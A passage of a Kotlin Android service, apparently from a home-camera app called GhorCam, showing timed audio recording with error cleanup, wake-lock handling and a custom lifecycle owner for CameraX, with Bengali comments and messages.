            recorder.setAudioSamplingRate(44_100)
            recorder.setOutputFile(file.absolutePath)
            recorder.prepare()
            recorder.start()
            val deadline = System.currentTimeMillis() + seconds * 1000L
            while (System.currentTimeMillis() < deadline) {
                delay(500)
            }
            recorder.stop()
        } catch (e: Exception) {
            try {
                recorder.reset()
            } catch (_: Exception) {
            }
            try {
                recorder.release()
            } catch (_: Exception) {
            }
            file.delete()
            throw IllegalStateException("অডিও রেকর্ডিং ব্যর্থ: ${e.message}")
        }
        try {
            recorder.release()
        } catch (_: Exception) {
        }
        if (!file.exists() || file.length() == 0L) throw IllegalStateException("অডিও ফাইল খালি")
        file
    }

    /* ─────────────────────────────── wake lock ─────────────────────────────── */

    private fun acquireWakeLock() {
        try {
            val pm = getSystemService(PowerManager::class.java)
            if (wakeLock == null) {
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "GhorCam::service").apply {
                    setReferenceCounted(false)
                }
            }
            wakeLock?.let { if (!it.isHeld) it.acquire(10 * 60 * 1000L) }
        } catch (_: Exception) {
        }
    }

    private fun releaseWakeLock() {
        try {
            wakeLock?.let { if (it.isHeld) it.release() }
        } catch (_: Exception) {
        }
        wakeLock = null
    }
}

/** CameraX-এর জন্য সার্ভিসের নিজের লাইফসাইকল। */
private class ServiceLifecycleOwner : LifecycleOwner {
    private val registry = LifecycleRegistry(this)
    override val lifecycle: Lifecycle get() = registry

    fun toResumed() {
        registry.handleLifecycleEvent(Lifecycle.Event.ON_CREATE)
        registry.handleLifecycleEvent(Lifecycle.Event.ON_START)
        registry.handleLifecycleEvent(Lifecycle.Event.ON_RESUME)
    }

    fun toDestroyed() {
        try {
            registry.handleLifecycleEvent(Lifecycle.Event.ON_PAUSE)
            registry.handleLifecycleEvent(Lifecycle.Event.ON_STOP)
            registry.handleLifecycleEvent(Lifecycle.Event.ON_DESTROY)
        } catch (_: Exception) {
        }
    }
}
